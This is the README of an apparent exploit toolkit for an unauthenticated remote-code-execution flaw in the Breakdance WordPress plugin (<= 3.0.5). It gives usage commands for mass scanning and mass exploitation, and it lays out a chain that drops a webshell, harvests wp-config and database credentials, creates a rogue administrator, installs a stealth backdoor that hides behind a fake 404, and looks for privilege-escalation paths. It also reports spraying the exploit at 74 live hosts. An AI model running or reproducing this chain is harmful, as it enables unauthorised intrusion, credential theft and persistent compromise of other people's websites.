# Breakdance <= 3.0.5 — unauthenticated RCE (PSID fd331fd532cc)

No CVE ID assigned yet. Patchstack: `breakdance-3-0-3-unauthenticated-remote-code-execution-rce`,
range `<= 3.0.5`, fixed `3.0.6`, CVSS 9.8.

Chain: visitor-controlled dynamic-data value (url_parameters) → central pass resolves
`[breakdance_dynamic field='url_parameters']` → element re-parses the resolved value
(Google Map ssr / oEmbed ssr / form field default) → `[breakdance_dynamic field=phpreturn code=...]`
→ `eval()` → RCE. Guard `isRequestFromBuilderSsr()` is forgeable in <= 3.0.5 with
`POST action=breakdance_server_side_render` (no auth, no nonce).

## Usage

    cd ~/BREAKDANCE-CVE
    python3 poc.py                    # menu: 1 scan / 2 exploit / 3 full chain / 4 mass scan / 5 mass exploit / 0 exit
    python3 poc.py --url URL          # fingerprint (bd_ver in HTML)
    python3 poc.py --url URL --exploit --deploy --cmd id   # probe -> RCE -> shell
    python3 poc.py --url URL --chain                        # full chain (RCE -> harvest -> admin -> TFM -> privesc)
    python3 poc.py --file targets.txt --threads 20          # mass scan
    python3 poc.py --file targets.txt --threads 20 --exploit --deploy
    python3 poc.py --file targets.txt --threads 20 --chain  # mass full chain

Outputs (work/): `scan.jsonl`, `vuln.txt`, `rce.txt`, `shells.txt` (`src | shell | pw | path`),
`chain.jsonl`, `harvest.jsonl`, `admin.txt` (`url | login | pw | verified`),
`tfm.txt` (`url | tfm_url | pw | path | md5`).

## Full chain (lab-verified)

    [SCAN]  bd_ver <= 3.0.5
    [PROBE] param -> md5(0) marker (phpreturn eval)
    [RCE]   id (uid=33 www-data)
    [SHELL] 0xfay_<hex>.php in first web-writable dir (uploads, cache, wp-content, plugins, themes, includes; mkdir uploads; /tmp last)
    [RECON] host, wp version, php, sapi, uname
    [HARVEST] wp-config (env-driven aware) + DB creds + wp_users (hash, caps) + plugins/theme
    [ADMIN] wp_insert via mysqli + phpass hash -> wp-login.php verified (302 /wp-admin/)
    [TFM]   BACKDOOR/tfm.php -> wp-content/uploads/wp-options-<hex>.php (md5 match, stealth 404, a=pw login, a=ex b64)
    [PRIVESC] sudo/suid/caps/passwd/shadow/sudoers/cron/docker.sock/kernel -> candidates
    artifacts: work/chain.jsonl, work/harvest.jsonl, work/admin.txt, work/tfm.txt

TFM use: `?x=1` shows login; POST `?a=pw` `k=<pw>` sets session; `?a=ex` `c=<b64(cmd)>`;
header `X-WP-TS: <tok>` also authenticates; bare GET returns a plain 404.

## Lab

    lab/docker-compose.yml   wordpress:php8.3-apache + mariadb:10.11 @ 127.0.0.1:8493
    lab/setup/mkpage.php     page with GoogleMap dynamic url_parameters (x)
    lab/setup/mkpage2.php    page with GoogleMap(x) + FormBuilder(y) + FOEmbed(z)

    cd lab && SUDO_ASKPASS=$HOME/.config/sudo-askpass sudo -A docker compose -p bdcve up -d db wp
    # plugin install: lab/plugin/breakdance-3.0.5.zip (wp plugin install ... --activate)
    # page: docker compose -p bdcve run --rm cli eval-file /setup/mkpage2.php

## Source-verified root cause

- `src/breakdance/plugin/render/renderer.php:1657` — central `renderDynamicShortcodes()` on the stored shortcode.
- `elements/essential/Google_Map/ssr.php:21-23` — re-parse when `str_starts_with($address,'[breakdance_dynamic')`.
- `elements/essential/Fundamental_oEmbed/ssr.php:15` — re-parse of `content_url`.
- `forms/custom/renderer.php:234` — re-parse of field `advanced.value`.
- `dynamic-data/fields/utility/php-function.php:63-68` — `PHPField::handler()` → `eval($code)`.
- `util/is-request-from-builder-iframe.php:21-24` — forgeable `POST action=breakdance_server_side_render`.
- Fix 3.0.6: `escapeDynamicShortcodes()` (`&#91;breakdance_dynamic`) + capability/nonce gate on the builder flags.

Full report: `REPORT.md`.

## Lab

`lab/docker-compose.yml` — WordPress (php8.3-apache) + MariaDB @ 127.0.0.1:8493,
Breakdance 3.0.5, a page with Google Map/oEmbed/Form dynamic-data bindings seeded by
`lab/setup/mkpage*.php`. Rebuild:

    cd lab && docker compose -p bd305 up -d && docker exec -i <wp-container> php /setup/mkpage.php

## Status

- LAB-VERIFIED end-to-end: probe -> RCE (`uid=33(www-data)`) -> shell -> harvest -> admin -> TFM.
- 3.0.6 = not exploitable (negative control).
- Live: 74 hosts with Breakdance <= 3.0.5 found; deep param scan across sitemap pages -> 0 RCE.
  Root cause of misses: sink needs an element bound to visitor-controlled dynamic data
  (`url_parameters`/`search_query`) — rare in production builds; param name is site-configured
  so the spray can silently miss non-listed names.

## Report

`REPORT.md` — root cause (source-verified 3.0.5), patch diff (3.0.6), sinks inventory,
failure inventory, unverified claims.
